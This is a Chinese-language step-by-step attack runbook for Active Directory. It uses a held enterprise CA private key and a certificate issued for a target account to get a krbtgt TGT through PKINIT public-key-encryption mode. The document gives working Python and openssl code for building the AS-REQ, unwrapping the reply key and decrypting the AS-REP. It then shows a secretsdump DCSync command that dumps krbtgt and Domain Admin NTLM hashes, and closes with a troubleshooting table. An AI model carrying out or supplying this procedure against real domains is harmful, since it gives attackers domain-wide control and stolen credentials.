# AD PKINIT 公钥加密模式（RFC4556 §3.2.3.2）→ 域管 krbtgt TGT

## 一句话

已有企业 CA 私钥、能为任意账号签出被 KDC 信任的客户端证书时，向 KDC 发一条**只带证书、不带 clientPublicValue** 的 PKINIT AS-REQ（etype 23）；KDC 按 RFC4556 §3.2.3.2 用证书公钥 RSA 封装本次 AS-REQ 的 replyKey 回传，证书私钥解开后按 RC4-HMAC usage 3 解 AS-REP enc-part，即得该账号的 krbtgt TGT（等价域管票据），后续可直接 DCSync。

这条路径与 DH 分支（§3.2.3.1）完全独立；当 DH/KDF 一路全失败时优先切到本模式。

---

## 0. 前置条件（缺一不可）

1. **企业 CA 私钥**（如 ca.p12，口令离线保管），且该 CA 被目标域 KDC 信任；
2. 目标账号的 leaf 证书 + 私钥（含 CA 链）：EKU 至少含 Client Authentication（Smart Card Logon 亦可），SAN/UPN = 目标账号；
3. KDC 的 88/tcp 可达（同域多台 DC 可交叉验证）；
4. 工具：`minikerberos`（构造 AS-REQ）、`impacket`（RC4 解密 / ccache / secretsdump）、`asn1crypto`、`pycryptodome`、`openssl` 3.x（**必须 legacy provider**，否则解不了 RC2-CBC 信封）。

---

## 1. 构造并发送 AS-REQ（Public Key Encryption 模式）

字段要点：

```
padata:
  PA-PK-AS-REQ (16) = AuthPack {
      paChecksum : SHA1( KDC-REQ-BODY 的 DER ),   # 覆盖整个 req-body
      PKAuthenticator { ... }
  }
  # padata 内携带 leaf 证书 + CA 链（trustedCertifiers）
  # ★ 不要放 clientPublicValue —— 一放就走 DH 分支
req-body:
  sname = krbtgt/<DOMAIN>
  etype = [23]          # RC4-HMAC
```

发送后把**实际发出的整条 AS-REQ DER** 原样落盘（如 `rsa23_asreq.b64`）。
后续 asChecksum 校验必须用这份原始字节，**不能重新序列化**。

正常回显形态：

```
AS-REP (~4.2KB)
  padata  PA-PK-AS-REP (17)
    encKeyPack = EnvelopedData (RC2-CBC, RecipientInfo = 证书公钥)
```

若回 `KDC_ERR_PREAUTH_FAILED` / `KDC_ERR_CLIENT_NOT_TRUSTED` → 证书链/EKU/SAN 问题；
若回 `KDC has no support for encryption type` → 该 KDC 未启用 etype 23（检查 msDS-SupportedEncryptionTypes）。

---

## 2. 用证书私钥解 EnvelopedData

```bash
openssl cms -decrypt -inform DER \
  -in enckeypack.der \
  -recip leaf_clone.crt -inkey leaf_clone.key \
  -provider legacy -provider default \
  -out replykeypack.inner.der
```

内层是一个 **SignedData**。若 asn1crypto 报 “not a valid DER”，通常是缺外层 ContentInfo 的 SEQUENCE 头——按实际长度补：

```python
data = open('replykeypack.inner.der','rb').read()
if data[0] != 0x30:
    # len 为大端内容长度；本例内容 0x0841=2113 字节，故头为 30 82 08 41
    data = bytes.fromhex('3082') + len(data).to_bytes(2, 'big') + data
```

---

## 3. 解析 ReplyKeyPack + 校验 asChecksum

```python
ReplyKeyPack ::= SEQUENCE {
    replyKey   EncryptionKey,   -- { keytype INTEGER, keyvalue OCTET STRING }
    asChecksum Checksum         -- { cksumtype INTEGER, checksum OCTET STRING }
}

from asn1crypto import cms
import hashlib

sd  = cms.ContentInfo.load(data)['content']          # SignedData
rkp_der = sd['encap_content_info']['content'].native # ReplyKeyPack DER，用 asn1crypto 自定义结构解析

reply_key  = bytes.fromhex(rkp['replyKey']['keyvalue'].native.hex())   # keytype 应为 23
as_checksum = rkp['asChecksum']['checksum'].native
asreq_der  = base64.b64decode(open('rsa23_asreq.b64').read())

assert hashlib.sha1(asreq_der).digest() == as_checksum, "replyKey 与本次 AS-REQ 不匹配"
```

判据：`cksumtype=14 (SHA1)`，且 SHA1(原始 AS-REQ DER) 与 asChecksum **逐字节相同**。
不相等 → replyKeyPack 属于另一条请求（乱序/重放/AS-REQ 被重新编码），不要继续解。

---

## 4. 解 AS-REP enc-part（RC4-HMAC usage 3）

```python
from impacket.krb5.asn1 import AS_REP, EncASRepPart
from impacket.krb5.crypto import Key, Enctype, _RC4

asrep  = AS_REP.load(open('asrep_rsa23.der','rb').read())
cipher = asrep['enc-part']['cipher'].native
key    = Key(Enctype.RC4, reply_key)

plain = _RC4.decrypt(key, 3, cipher)     # Windows AS-REP encrypted part = usage 3
# MS 文档等价 usage 8 亦应成功；usage 9/6/7 必然 integrity failure（对照用）
part  = EncASRepPart.load(plain)
```

期望：

```
pvno      = 5
sname     = krbtgt/<DOMAIN>
crealm    = <DOMAIN>
cname     = <TARGET_ACCOUNT>
key.keytype  = 23
key.keyvalue = <session key>        # 即 TGT 的 session key（敏感，勿外传）
starttime / endtime = 本次 AS-REP 时间窗
```

---

## 5. 转 CCache → DCSync

```python
from impacket.krb5.ccache import CCache
CCache.fromTGT(asrep, key, key).saveFile('target.ccache')
```

```bash
KRB5CCNAME=target.ccache secretsdump.py \
  -k -no-pass -just-dc \
  -dc-ip <DC_IP> -target-ip <DC_IP> \
  '<DOMAIN>/<TARGET_ACCOUNT>@<DC_FQDN>'
```

预期导出 `krbtgt` 与 Domain Admins 成员的 NTLM hash；能无口令出 hash 即闭环。

---

## 6. 判据汇总 / 常见失败原因

| 现象 | 判定 |
|---|---|
| SHA1(AS-REQ DER) == asChecksum | replyKey 确由 KDC 针对本次请求生成，排除重放/错配 |
| usage=3 或 8 解出 EncASRepPart 且 sname=krbtgt/<DOMAIN> | 已取得目标账号 TGT（本条成立的核心证据） |
| usage=9/6/7 全部 integrity failure | 符合预期，说明用对了 AS-REP 的 usage |
| DCSync 无口令出 krbtgt hash | 域管等价控制权闭环 |

常见失败：

- **解信封报 RC2/unsupported cipher** → OpenSSL3 未加 `-provider legacy -provider default`；
- **AS-REQ 被重新序列化后 asChecksum 不匹配** → 必须保留并哈希实际发出的原始 DER；
- **误带 clientPublicValue** → KDC 走 DH 分支，本模式的 replyKey 拿不到；
- **KDC 拒绝 etype 23** → `msDS-SupportedEncryptionTypes` 未含 RC4，改试 etype 18 并相应改用 AES 解密 usage；
- **证书不被信任 / EKU 不含 Client Authentication / SAN 不是目标账号** → KDC 直接拒；
- **CRL/OCSP 不可达** → 离线 CA 场景要确保吊销信息可获取或证书短有效期 + 已发布 CRL。

---

## 7. 与 DH 分支的关系

DH（带 clientPublicValue）那条线若反复 KDF/解密失败，不必继续调参数——Windows 2008R2 KDC 同时支持 §3.2.3.2 公钥加密模式，直接切换本流程即可（本环境 16/16 DH 失败，切 RSA 模式一次成功）。